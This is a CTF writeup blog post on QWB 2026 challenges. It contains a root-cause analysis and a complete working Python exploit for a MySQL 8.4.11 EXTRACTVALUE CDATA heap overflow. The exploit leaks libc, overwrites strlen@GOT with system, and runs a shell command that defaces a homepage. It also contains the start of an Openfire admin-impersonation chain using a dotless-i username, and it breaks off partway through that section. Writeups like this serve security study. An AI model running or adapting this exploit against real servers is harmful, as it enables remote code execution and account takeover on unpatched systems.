---
title: "QWB 2026 mysql-shop && happycms && gitlab-org && magic Writeup"
slug: "qwb-2026-writeup"
date: 2026-11-28T12:00:00+08:00
lastmod: 2026-11-30T14:04:30+08:00
description: "Four challenge writeups, from MySQL and Openfire to GitLab KAS and a Solana arena."
categories: ["CTF"]
tags: ["QWB", "MySQL", "Openfire", "GitLab", "Solana"]
searchAliases: ["强网杯", "Qiangwangbei", "QWB 2026"]
tocOpen: true
---

These are four challenges from QWB (Qiangwangbei) 2026. In mysql-shop, a low-privilege SQL query reaches an XML parsing bug and ultimately executes code. In happycms, Openfire applies two username comparison rules, allowing a separate account to obtain an administrator identity. In gitlab-org, KAS environment matching reaches a Ruby regex engine bug. In magic, an on-chain authorization bypass is combined with a referee that reads the wrong transaction.

Neither gitlab-org nor magic was demonstrated on stage. The sections below document analysis and local verification in the challenge environments.

## mysql-shop


### Approach

The supplied `player` account can only `SELECT` from `sample_store.*`. Ordinary SQL file export is not available, but `EXTRACTVALUE` accepts XML we control. Following its CDATA parser reveals that an unterminated section produces an invalid length and eventually overwrites an adjacent heap object.

The plan is to shape the heap with a long user-variable name containing NUL, use the corrupted object to leak a libc pointer and overwrite `strlen@GOT`, then trigger `system` through SELECT column metadata. The exploit uses MySQL on port 3306; HTTP is only used to check whether the shared homepage changed.

This chain needs the challenge’s low-privilege credentials and depends on the target’s SQL escaping, writable GOT, libc offsets, and metadata path; it is not a generic exploit for every MySQL installation. In the tested setup, MySQL 8.4.11 and Nginx share a site volume that the database container can write.

The available 8.4.0–8.4.11 tags retain the relevant branch, while the inspected 8.4.13 and 8.4.13.1 sources include a check; no public 8.4.12 tag was available to inspect. The [2006 change](https://github.com/mysql/mysql-server/commit/9bf1fb4c198f6a80dbee8d0ff3e2f279a415ba89) introduced the CDATA scanner, and the [2026 change](https://github.com/mysql/mysql-server/commit/295b58e4d3be9cac3c9f8cf953255a7f89682e6e) added an error for an unterminated section. Version 8.4.0 is only the earliest affected **8.4** tag inspected, not necessarily the first affected MySQL release.

### Root cause

#### Entry point and invalid XML length

Start at `SELECT EXTRACTVALUE(...)`. `Item_func_xml_extractvalue::val_str` parses the XML argument and renders the XPath node set. If the parser fails to report an error, rendering continues with the invalid node.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2481-2497`**

```c++
String *Item_func_xml_extractvalue::val_str(String *str) {
  String *res;
  null_value = false;
  if (!nodeset_func && parse_xpath(args[1])) {
    assert(is_nullable());
    null_value = true;
    return nullptr;
  }

  tmp_value.set("", 0, collation.collation);
  if (!nodeset_func || !(res = args[0]->val_str(str)) ||
      !parse_xml(res, &pxml) || !(res = nodeset_func->val_str(&tmp_value))) {
    null_value = true;
    return nullptr;
  }
  return res;
}
```

The wrapper registers `xml_value` as a callback and passes the whole input to `my_xml_parse`. A successful parser return allows node rendering to continue.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2444-2479`**

```c++
static bool parse_xml(String *raw_xml, ParsedXML *parsed_xml_buf) {
  MY_XML_PARSER p;
  MY_XML_USER_DATA user_data;
  int rc;

  parsed_xml_buf->clear();

  /* Prepare XML parser */
  my_xml_parser_create(&p);
  p.flags = MY_XML_FLAG_RELATIVE_NAMES | MY_XML_FLAG_SKIP_TEXT_NORMALIZATION;
  user_data.level = 0;
  user_data.pxml = parsed_xml_buf;
  user_data.parent = 0;
  my_xml_set_enter_handler(&p, xml_enter);
  my_xml_set_value_handler(&p, xml_value);
  my_xml_set_leave_handler(&p, xml_leave);
  my_xml_set_user_data(&p, &user_data);

  /* Add root node */
  p.current_node_type = MY_XML_NODE_TAG;
  xml_enter(&p, raw_xml->ptr(), 0);

  /* Execute XML parser */
  if ((rc = my_xml_parse(&p, raw_xml->ptr(), raw_xml->length())) != MY_XML_OK) {
    char buf[128];
    snprintf(buf, sizeof(buf) - 1, "parse error at line %d pos %lu: %s",
             my_xml_error_lineno(&p) + 1,
             static_cast<ulong>(my_xml_error_pos(&p)) + 1,
             my_xml_error_string(&p));
    push_warning_printf(current_thd, Sql_condition::SL_WARNING, ER_WRONG_VALUE,
                        ER_THD(current_thd, ER_WRONG_VALUE), "XML", buf);
  }
  my_xml_parser_free(&p);

  return rc == MY_XML_OK;
}
```

The first issue is the CDATA terminator. The scanner starts with `a.beg` and `a.end` at the same position. If it never finds `]]>`, `a.end` is not updated, but the token is still returned as `MY_XML_CDATA`.

**MySQL 8.4.11, `strings/xml.cc:164-185`**

```c++
  a->beg = p->cur;
  a->end = p->cur;

  if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<!--"))) {
    for (; p->cur < p->end; p->cur++) {
      if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("-->"))) {
        p->cur += 3;
        break;
      }
    }
    a->end = p->cur;
    lex = MY_XML_COMMENT;
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    lex = MY_XML_CDATA;
```

The parser then advances the beginning by nine bytes and moves the end back by three. The actual difference is `-12`, which becomes `2^64 - 12` when converted to a 64-bit `size_t`. The unterminated CDATA is not rejected before the callback.

**MySQL 8.4.11, `strings/xml.cc:335-350`**

```c++
  while (p->cur < p->end) {
    MY_XML_ATTR a;
    if (p->cur[0] == '<') {
      int lex;
      int question = 0;
      int exclam = 0;

      lex = my_xml_scan(p, &a);

      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

`my_xml_value` only invokes the registered callback. The callback stores the bad length as node `beg/end` pointers; it does not copy bytes yet.

**MySQL 8.4.11, `strings/xml.cc:221-223`**

```c++
static int my_xml_value(MY_XML_PARSER *st, const char *str, size_t len) {
  return (st->value) ? (st->value)(st, str, len) : MY_XML_OK;
}
```

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2396-2407`**

```c++
int xml_value(MY_XML_PARSER *st, const char *attr, size_t len) {
  auto *data = reinterpret_cast<MY_XML_USER_DATA *>(st->user_data);
  MY_XML_NODE node;

  node.parent = data->parent;  // Set parent for the new text node to old parent
  node.level = data->level;
  node.type = MY_XML_NODE_TEXT;
  node.beg = attr;
  node.end = attr + len;
  data->pxml->push_back(node);
  return MY_XML_OK;
}
```

The overwrite happens during XPath rendering. The node length reaches `String::append`; on the target’s ASCII-compatible character-set path, `m_length + arg_length` wraps while `memcpy` still receives the huge length. In local debugging, the argument was `18446744073709551604`, and the adjacent heap object was overwritten.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:162-184`**

```c++
  String *val_str(String *str) override {
    XPathFilter res;
    val_nodeset(&res);
    ActiveNodes active(pxml.size(), false);
    for (auto &flt : res) {
      for (uint j = 0; j < pxml.size(); j++) {
        const MY_XML_NODE *node = &pxml[j];
        if (node->type == MY_XML_NODE_TEXT && node->parent == flt.num)
          active[j] = true;
      }
    }

    str->length(0);
    str->set_charset(collation.collation);
    for (uint i = 0; i < pxml.size(); i++) {
      if (active[i]) {
        const MY_XML_NODE *node = &pxml[i];
        if (str->length()) str->append(" ", 1, &my_charset_latin1);
        str->append(node->beg, node->end - node->beg);
      }
    }
    return str;
  }
```

**MySQL 8.4.11, `sql-common/sql_string.cc:435-457`**

```c++
bool String::append(const char *s, size_t arg_length) {
  if (!arg_length) return false;

  /*
    For an ASCII incompatible string, e.g. UCS-2, we need to convert
  */
  if (m_charset->mbminlen > 1) {
    const size_t add_length = arg_length * m_charset->mbmaxlen;
    uint dummy_errors;
    if (mem_realloc(m_length + add_length)) return true;
    m_length += copy_and_convert(m_ptr + m_length, add_length, m_charset, s,
                                 arg_length, &my_charset_latin1, &dummy_errors);
    return false;
  }

  /*
    For an ASCII compatible string we can just append.
  */
  if (mem_realloc_exp(m_length + arg_length)) return true;
  memcpy(m_ptr + m_length, s, arg_length);
  m_length += arg_length;
  return false;
}
```

#### Controlled object, leak, and write

The overwrite needs a useful adjacent object. The PoC uses a quoted user-variable name containing `\0`: the grammar accepts a text token after `@`, and the target’s `@@sql_mode` does not include `NO_BACKSLASH_ESCAPES`, so the lexer decodes `\0` as NUL.

**MySQL 8.4.11, `sql/sql_yacc.yy:11456-11470`**

```c++
in_expression_user_variable_assignment:
          '@' ident_or_text SET_VAR expr
          {
            push_warning(YYTHD, Sql_condition::SL_WARNING,
                         ER_WARN_DEPRECATED_SYNTAX,
                         ER_THD(YYTHD, ER_WARN_DEPRECATED_USER_SET_EXPR));
            $$ = NEW_PTN PTI_variable_aux_set_var(@$, $2, $4);
          }
        ;

rvalue_system_or_user_variable:
          '@' ident_or_text
          {
            $$ = NEW_PTN PTI_user_variable(@$, $2);
          }
```

**MySQL 8.4.11, `sql/sql_lex.cc:1086-1103`**

```c++
          if (!(lip->m_thd->variables.sql_mode & MODE_NO_BACKSLASH_ESCAPES) &&
              *str == '\\' && str + 1 != end) {
            switch (*++str) {
              case 'n':
                *to++ = '\n';
                break;
              case 't':
                *to++ = '\t';
                break;
              case 'r':
                *to++ = '\r';
                break;
              case 'b':
                *to++ = '\b';
                break;
              case '0':
                *to++ = 0;  // Ascii null
                break;
```

The name check stops at NUL, but allocation still uses the full `name.length()`. The prefix therefore passes the check while the suffix controls the size of the `user_var_entry` allocation. This helps arrange the heap; it is not the cause of the out-of-bounds write.

**MySQL 8.4.11, `sql/table.cc:3783-3812`**

```c++
bool check_column_name(const Name_string &namestring) {
  size_t valid_length = 0;
  bool length_error = false;
  if (validate_string(system_charset_info, namestring.ptr(),
                      namestring.length(), &valid_length, &length_error)) {
    return true;
  }
  const char *name = namestring.ptr();
  // name length in symbols
  size_t name_length = 0;
  bool last_char_is_space = true;
  const char *name_end = name + namestring.length();
  const bool is_multibyte = use_mb(system_charset_info);

  while (*name) {
    last_char_is_space = my_isspace(system_charset_info, *name);
    if (is_multibyte) {
      const int len = my_ismbchar(system_charset_info, name, name_end);
      if (len) {
        name += len;
        name_length++;
        continue;
      }
    }
    name++;
    name_length++;
  }
  /* Error if empty or too long column name */
  return last_char_is_space || (name_length > NAME_CHAR_LEN);
}
```

**MySQL 8.4.11, `sql/item_func.cc:6079-6094`**

```c++
user_var_entry *user_var_entry::create(THD *thd, const Name_string &name,
                                       const CHARSET_INFO *cs) {
  if (check_column_name(name)) {
    my_error(ER_ILLEGAL_USER_VAR, MYF(0), name.ptr());
    return nullptr;
  }

  user_var_entry *entry;
  const size_t size =
      ALIGN_SIZE(sizeof(user_var_entry)) + (name.length() + 1) + extra_size;
  if (!(entry = (user_var_entry *)my_malloc(key_memory_user_var_entry, size,
                                            MYF(MY_WME | ME_FATALERROR))))
    return nullptr;
  entry->init(thd, name, cs);
  return entry;
}
```

The PoC changes the `user_var_entry` fields: `m_ptr` points to writable `strlen@GOT`, the length is set to 16, and `m_owner` points to usable zero-initialized lock storage in the target image. `SELECT HEX(@victim)` then reads a libc pointer from the GOT. This leak was observed in the VM.

**MySQL 8.4.11, `sql/item_func.h:3110-3136`**

```c++
  static const size_t extra_size = sizeof(double);
  char *m_ptr;         ///< Value
  size_t m_length;     ///< Value length
  Item_result m_type;  ///< Value type
  THD *m_owner;
  /**
    Set to the id of the most recent query that has used the variable.
    Used in binlogging: When set, there is no need to add a reference to this
    variable to the binlog. Imagine it is this:

        INSERT INTO t SELECT @a:=10, @a:=@a+1.

    Then we have a Item_func_get_user_var (because of the `@a+1`) so we
    think we have to write the value of `@a` to the binlog. But before that,
    we have a Item_func_set_user_var to create `@a` (`@a:=10`), in this we mark
    the variable as "already logged" so that it won't be logged
    by Item_func_get_user_var (because that's not necessary).
  */
  query_id_t m_used_query_id;

 public:
  user_var_entry() = default; /* Remove gcc warning */

  THD *owner_session() const { return m_owner; }

  Simple_cstring entry_name;  // Variable name
  DTCollation collation;      // Collation with attributes
```

For the write, the PoC assigns a 15-byte string. `store` passes a length of 16 to `mem_realloc`, matching the forged `m_length`, so reallocation is skipped and the bytes go directly to `m_ptr`. The first eight bytes contain the calculated `system` address; the next seven preserve the adjacent GOT pointer, and the final NUL replaces its already-zero high byte.

**MySQL 8.4.11, `sql/item_func.cc:6096-6112`**

```c++
bool user_var_entry::mem_realloc(size_t length) {
  if (length <= extra_size) {
    /* Enough space to store value in value struct */
    free_value();
    m_ptr = internal_buffer_ptr();
  } else {
    /* Allocate an external buffer */
    if (m_length != length) {
      if (m_ptr == internal_buffer_ptr()) m_ptr = nullptr;
      if (!(m_ptr = (char *)my_realloc(
                key_memory_user_var_entry_value, m_ptr, length,
                MYF(MY_ALLOW_ZERO_PTR | MY_WME | ME_FATALERROR))))
        return true;
    }
  }
  return false;
}
```

**MySQL 8.4.11, `sql/item_func.cc:6126-6149`**

```c++
bool user_var_entry::store(const void *from, size_t length, Item_result type) {
  assert_locked();

  // Store strings with end \0
  if (mem_realloc(length + (type == STRING_RESULT))) return true;
  if (type == STRING_RESULT) m_ptr[length] = 0;  // Store end \0

  // Avoid memcpy of a my_decimal object, use copy CTOR instead.
  if (type == DECIMAL_RESULT) {
    assert(length == sizeof(my_decimal));
    const my_decimal *dec = static_cast<const my_decimal *>(from);
    dec->sanity_check();
    new (m_ptr) my_decimal(*dec);
  } else if (length > 0) {
    memcpy(m_ptr, from, length);
  }

  m_length = length;
  m_type = type;

  set_used_query_id(current_thd->query_id);

  return false;
}
```

#### Command trigger and fix

One call remains. When sending SELECT metadata, MySQL calls `strlen` on the column name. This build uses the SELECT literal as `field->col_name`, which local GDB tracing confirmed. After the GOT overwrite, the column name `printf 'pwned by Laboris' > /srv/www/index.html` becomes the argument to `system`.

**MySQL 8.4.11, `sql/protocol_classic.cc:3179-3189`**

```c++
  if (has_client_capability(CLIENT_PROTOCOL_41)) {
    if (store_string(STRING_WITH_LEN("def"), cs) ||
        store_string(field->db_name, strlen(field->db_name), cs) ||
        store_string(field->table_name, strlen(field->table_name), cs) ||
        store_string(field->org_table_name, strlen(field->org_table_name),
                     cs) ||
        store_string(field->col_name, strlen(field->col_name), cs) ||
        store_string(field->org_col_name, strlen(field->org_col_name), cs) ||
        packet->mem_realloc(packet->length() + 12)) {
      send_metadata = false;
      return true;
```

The MySQL 8.4.13 source adds a separate unterminated-CDATA token and returns an XML error before the subtraction. These excerpts are from the inspected release tag; the same PoC was not run against 8.4.13.

**MySQL 8.4.13, `strings/xml.cc:179-193`**

```c++
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    if (a->end == a->beg) {
      p->cur = p->end;
      a->end = p->cur;
      lex = MY_XML_CDATA_UNTERMINATED;
    } else
      lex = MY_XML_CDATA;
```

**MySQL 8.4.13, `strings/xml.cc:352-363`**

```c++
      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA_UNTERMINATED) {
        sprintf(p->errstr, "unexpected END-OF-INPUT");
        return MY_XML_ERROR;
      }

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

The fix needs to verify the closing delimiter and ensure `end >= beg` before calculating the length. I inspected the fixed source, but did not run the same PoC against 8.4.13.

### Exploitation and verification

The test environment was the official MySQL 8.4.11 container with Oracle Linux 9 userland inside an x86-64 Debian 13.8 VM; the attacker client used Python 3.14.6 and PyMySQL 1.4.6. Actual `SHOW GRANTS` output gave `USAGE ON *.*` and `SELECT ON sample_store.*`; `@@secure_file_priv` was `NULL`, and `@@sql_mode` did not contain `NO_BACKSLASH_ESCAPES`. Ordinary SQL file export was therefore not the homepage-write route.

Save the script below as `poc/exploit_mysql_shop.py`, install PyMySQL, and provide the supplied `player` password with `--password` or `MYSQL_SHOP_PASSWORD`:

```bash
python3 poc/exploit_mysql_shop.py --password "$MYSQL_SHOP_PASSWORD"
```

The trigger uses the **MySQL protocol**, not HTTP. The script executes `EXTRACTVALUE`, reads and assigns the user variable, and sends the final SELECT. Its XML argument is `b"P" * 352 + b"<![CDATA[" + forged_suffix()`, deliberately without a CDATA terminator. The source and run output were preserved; the raw MySQL packets were not.

In a local control, eight grooming queries with closed CDATA completed normally. The malformed query then leaked libc in the matching local image, and a GDB hardware watchpoint recorded the GOT write. The first target attempt without grooming missed the heap layout; after eight grooming queries, the chain succeeded. The original homepage contained `<h1>Sample store</h1>`; an independent `curl` returned `pwned by Laboris` after exploitation:

```txt
attempt 1: heap grooming
libc=0x7fc03f45b000 system=0x7fc03f4aa520
verified http://192.168.100.123/: pwned by Laboris
```

The script changes the shared homepage, and a missed heap layout can restart `mysqld`. This output is from the target environment; 8.4.13 was only checked at the source level.

Complete Python PoC:

```py
#!/usr/bin/env python3
"""MySQL 8.4.11 mysql-shop RCE, using only the supplied player SQL account.

Requires PyMySQL. The default target and password are read from the challenge
bundle; --password or MYSQL_SHOP_PASSWORD can override the latter.
"""

import argparse
import os
from pathlib import Path
import re
import struct
import time
from urllib.request import urlopen

import pymysql


GOT_STRLEN = 0x3C41488
STRLEN_LIBC_OFFSET = 0x16F7E0  # Resolved IFUNC in the supplied VM image/CPU.
SYSTEM_LIBC_OFFSET = 0x4F520
FAKE_OWNER = 0x4124E38  # LOCK_thd_data lands at zero-filled BSS 0x4126000.
PREFIX_LENGTH = 352
PAD_LENGTH = 359
NAME_TAIL = 269
WARMUP_FILLS = (0, 1, 2, 3, 4, 5, 3, 3)
HOME_TEXT = "pwned by Laboris"
HOME_COMMAND = "printf 'pwned by Laboris' > /srv/www/index.html"


def challenge_password() -> str:
    override = os.environ.get("MYSQL_SHOP_PASSWORD")
    if override:
        return override
    challenge = (Path(__file__).resolve().parent.parent / "timu.txt").read_text()
    match = re.search(r"player（密码([^）]+)）", challenge)
    if not match:
        raise ValueError("player password not found in timu.txt")
    return match.group(1)


def connect(args):
    return pymysql.connect(
        host=args.host,
        port=args.port,
        user="player",
        password=args.password,
        database="sample_store",
        connect_timeout=5,
        read_timeout=15,
    )


def variable_name(marker: str, pad: str) -> str:
    # The SQL lexer turns \\0 into NUL. check_column_name stops at NUL, while
    # user_var_entry::create allocates according to the full decoded length.
    return "A\\0" + marker + pad * max(0, NAME_TAIL - len(marker))


def setup_heap(cursor, fill_count: int) -> str:
    for index in range(fill_count):
        name = variable_name(f"f{index:04x}", "C")
        cursor.execute("SELECT @'" + name + "':=1")
        cursor.fetchall()

    cursor.execute(f"SELECT @pad:=REPEAT('A',{PAD_LENGTH})")
    cursor.fetchall()
    victim = variable_name("0000", "B")
    cursor.execute("SELECT @'" + victim + "':=1")
    cursor.fetchall()
    cursor.execute("SELECT @pad:=NULL")
    cursor.fetchall()
    return victim


def warmup(args, fill_count: int):
    # This valid XML has the same 352-byte text allocation and similar input
    # length as the vulnerable query; the trailing comment adds no output.
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[Q]]><!--" + b"R" * 510 + b"-->"
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, fill_count)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()
            cursor.execute("SELECT @'" + victim + "'")
            cursor.fetchall()


def forged_suffix() -> bytes:
    # The unterminated CDATA length wraps to SIZE_MAX-11. The exact image's
    # AVX512 memcpy writes our first 256 suffix bytes from output+353 onward.
    suffix = bytearray(b"Q" * 512)
    fields = {
        7: 0x195,                    # Adjacent malloc chunk header.
        15: (0x4D2 << 32) | 0x1B,
        23: 0x168,
        31: 0, 39: 0,               # entry_name fields, unused by lookup.
        47: GOT_STRLEN,              # user_var_entry::m_ptr.
        55: 16,                      # m_length includes space for final NUL.
        63: 0,                       # STRING_RESULT.
        71: FAKE_OWNER,              # m_owner for the assignment lock.
        79: 0, 87: 0, 95: 0,
        103: 0x3E7ECC0,              # utf8mb4 collation pointer.
        111: (3 << 32) | 2,
        119: 0,
    }
    for offset, value in fields.items():
        struct.pack_into("<Q", suffix, offset, value)
    return bytes(suffix)


def exploit_once(args):
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[" + forged_suffix()
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, 3)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()

            cursor.execute("SELECT HEX(@'" + victim + "')")
            observed = cursor.fetchone()[0]
            if not isinstance(observed, str) or len(observed) != 32:
                raise RuntimeError(f"heap layout missed (variable={observed!r})")
            leaked = bytes.fromhex(observed)
            strlen_address = struct.unpack("<Q", leaked[:8])[0]
            libc_base = strlen_address - STRLEN_LIBC_OFFSET
            if libc_base <= 0 or libc_base & 0xFFF or leaked[15] != 0:
                raise RuntimeError(f"unexpected GOT contents: {observed}")
            system_address = libc_base + SYSTEM_LIBC_OFFSET
            print(f"libc={libc_base:#x} system={system_address:#x}", flush=True)

            # user_var_entry::mem_realloc skips realloc when its forged
            # m_length matches new length+1. Preserve the next GOT pointer's
            # low seven bytes; its high byte is already zero.
            overwrite = struct.pack("<Q", system_address) + leaked[8:15]
            cursor.execute("SELECT HEX(@'" + victim + "':=%s)", (overwrite,))
            cursor.fetchall()

            # send_field_metadata calls strlen(field_name). Our chosen literal
            # becomes system(command) after the GOT write.
            cursor.execute("SELECT %s", (HOME_COMMAND,))
            cursor.fetchall()


def homepage_matches(url: str) -> tuple[bool, str]:
    with urlopen(url, timeout=5) as response:
        body = response.read(4096).decode("utf-8", errors="replace")
    return body.strip() == HOME_TEXT, body


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="192.168.100.123")
    parser.add_argument("--port", type=int, default=3306)
    parser.add_argument("--url", default="http://192.168.100.123/")
    parser.add_argument("--password", default=None)
    parser.add_argument("--attempts", type=int, default=3)
    args = parser.parse_args()
    args.password = args.password or challenge_password()

    for attempt in range(1, args.attempts + 1):
        print(f"attempt {attempt}: heap grooming", flush=True)
        try:
            for fill in WARMUP_FILLS:
                warmup(args, fill)
            exploit_once(args)
            ok, body = homepage_matches(args.url)
            if ok:
                print(f"verified {args.url}: {body.strip()}", flush=True)
                return 0
            print(f"command sent; homepage currently {body[:120]!r}", flush=True)
        except (pymysql.MySQLError, OSError, RuntimeError) as exc:
            print(f"attempt {attempt} failed: {exc}", flush=True)
        if attempt < args.attempts:
            time.sleep(3)  # Allow docker-compose to restart a crashed DB.

    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

## happycms


### Approach

Start with Openfire’s XMPP registration and SASL authentication. Register `admın`, where `ı` is U+0131, the dotless i. The account store treats it as distinct from `admin`, but the default authorization policy compares them with Java’s `equalsIgnoreCase` and considers them equal.

Authenticate as `admın` using the password chosen at registration while requesting authorization as `admin`. Once the session is bound, change the real administrator password over XMPP, log in to the management console, and upload a plugin. In the test, the plugin rewrote the public homepage, and an unauthenticated request returned `Hacked by Laboris`.

The chain requires in-band registration, password changes, the default case-insensitive authorization policy, and plugin upload to be enabled, as well as an existing `admin` account. The test used Openfire 5.1.2, XMPP on port 5222, and the management console on port 9090. One complete successful run was retained; other deployments may not meet these conditions.

### Root cause

The Java excerpts below were reconstructed with JADX 1.5.6 from the Openfire 5.1.2 and libidn 1.35 JARs on the VM. Line numbers refer to the decompiler output, not original source. Bytecode checks also confirmed the key calls. Start with registration: how can `admın` remain a separate user and later be treated as `admin`?

#### Anonymous registration of a distinct account

The registration handler defaults in-band registration and password changes to true unless overridden. A writable user provider is another prerequisite in this lab.

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX reconstruction, 93–96):**

```java
        JiveGlobals.migrateProperty("register.inband");
        JiveGlobals.migrateProperty("register.password");
        registrationEnabled = JiveGlobals.getBooleanProperty("register.inband", true);
        canChangePassword = JiveGlobals.getBooleanProperty("register.password", true);
```

The XMPP `jabber:iq:register` `set` IQ reaches this handler. A missing session is rejected, but an unauthenticated connected session can still enter the `set` branch. These two excerpts are from one large function; its `get` query branch between them is omitted.

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX reconstruction, 100–111):**

```java
    public IQ handleIQ(IQ packet) throws PacketException, UnauthorizedException {
        String username;
        User newUser;
        ClientSession session = this.sessionManager.getSession(packet.getFrom());
        IQ reply = null;
        if (session == null) {
            Log.warn("Error during registration. No session found for '{}'", packet.getFrom());
            IQ reply2 = IQ.createResultIQ(packet);
            reply2.setChildElement(packet.getChildElement().createCopy());
            reply2.setError(PacketError.Condition.internal_server_error);
            return reply2;
        }
```

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX reconstruction, 149–298):**

```java
        } else if (IQ.Type.set.equals(packet.getType())) {
            try {
                Element iqElement = packet.getChildElement();
                if (iqElement.element("remove") == null) {
                    String password = null;
                    String email = null;
                    String name = null;
                    Element formElement = iqElement.element("x");
                    if (formElement != null) {
                        DataForm registrationForm = new DataForm(formElement);
                        List<String> values = registrationForm.getField("username").getValues();
                        username = !values.isEmpty() ? values.get(0) : " ";
                        FormField field2 = registrationForm.getField("password");
                        if (field2 != null) {
                            List<String> values2 = field2.getValues();
                            password = !values2.isEmpty() ? values2.get(0) : " ";
                        }
                        FormField field3 = registrationForm.getField("email");
                        if (field3 != null) {
                            List<String> values3 = field3.getValues();
                            email = !values3.isEmpty() ? values3.get(0) : " ";
                        }
                        FormField field4 = registrationForm.getField("name");
                        if (field4 != null) {
                            List<String> values4 = field4.getValues();
                            name = !values4.isEmpty() ? values4.get(0) : " ";
                        }
                    } else {
                        username = iqElement.elementText("username");
                        password = iqElement.elementText("password");
                        email = iqElement.elementText("email");
                        name = iqElement.elementText("name");
                    }
                    if (email != null && email.matches("\\s*")) {
                        email = null;
                    }
                    if (name != null && name.matches("\\s*")) {
                        name = null;
                    }
                    if (username != null) {
                        Stringprep.nodeprep(username);
                    }
                    if (session.isAuthenticated()) {
                        boolean onlyPassword = false;
                        if (iqElement.elements().size() == 2 && iqElement.element("username") != null && iqElement.element("password") != null) {
                            onlyPassword = true;
                        }
                        if (password != null && !canChangePassword) {
                            IQ reply3 = IQ.createResultIQ(packet);
                            reply3.setChildElement(packet.getChildElement().createCopy());
                            reply3.setError(PacketError.Condition.forbidden);
                            return reply3;
                        }
                        if (!onlyPassword && !registrationEnabled) {
                            IQ reply4 = IQ.createResultIQ(packet);
                            reply4.setChildElement(packet.getChildElement().createCopy());
                            reply4.setError(PacketError.Condition.forbidden);
                            return reply4;
                        }
                        User user2 = this.userManager.getUser(session.getUsername());
                        if (user2.getUsername().equalsIgnoreCase(username)) {
                            if (password != null && !password.trim().isEmpty()) {
                                user2.setPassword(password);
                            }
                            if (!onlyPassword) {
                                user2.setEmail(email);
                            }
                            newUser = user2;
                        } else {
                            if (password == null || password.trim().isEmpty()) {
                                IQ reply5 = IQ.createResultIQ(packet);
                                reply5.setChildElement(packet.getChildElement().createCopy());
                                reply5.setError(PacketError.Condition.not_acceptable);
                                return reply5;
                            }
                            newUser = this.userManager.createUser(username, password, null, email);
                        }
                    } else {
                        if (!registrationEnabled) {
                            IQ reply6 = IQ.createResultIQ(packet);
                            reply6.setChildElement(packet.getChildElement().createCopy());
                            reply6.setError(PacketError.Condition.forbidden);
                            return reply6;
                        }
                        if (password == null || password.trim().isEmpty()) {
                            IQ reply7 = IQ.createResultIQ(packet);
                            reply7.setChildElement(packet.getChildElement().createCopy());
                            reply7.setError(PacketError.Condition.not_acceptable);
                            return reply7;
                        }
                        newUser = this.userManager.createUser(username, password, name, email);
                    }
                    if (newUser != null && name != null && !name.equals(newUser.getName())) {
                        newUser.setName(name);
                    }
                    reply = IQ.createResultIQ(packet);
                } else if (!registrationEnabled) {
                    reply = IQ.createResultIQ(packet);
                    reply.setChildElement(packet.getChildElement().createCopy());
                    reply.setError(PacketError.Condition.forbidden);
                } else {
                    if (!session.isAuthenticated()) {
                        throw new UnauthorizedException();
                    }
                    User user3 = this.userManager.getUser(session.getUsername());
                    this.userManager.deleteUser(user3);
                    this.rosterManager.deleteRoster(session.getAddress());
                    GroupManager.getInstance().deleteUser(user3);
                    IQ reply8 = IQ.createResultIQ(packet);
                    session.process(reply8);
                    Thread.sleep(10L);
                    StreamError error = new StreamError(StreamError.Condition.not_authorized);
                    for (ClientSession sess : this.sessionManager.getSessions(XMPPServer.getInstance().createJID(user3.getUsername(), null))) {
                        sess.close(error);
                    }
                    reply = null;
                }
            } catch (IllegalArgumentException e2) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_acceptable);
                Log.warn(e2.getMessage(), e2);
            } catch (UnsupportedOperationException e3) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_allowed);
            } catch (UserAlreadyExistsException e4) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.conflict);
            } catch (UserNotFoundException e5) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.bad_request);
            } catch (StringprepException e6) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.jid_malformed);
            } catch (Exception e7) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.internal_server_error);
                Log.error(e7.getMessage(), e7);
            }
        }
        if (reply == null) {
            return null;
        }
        session.process(reply);
        return null;
```
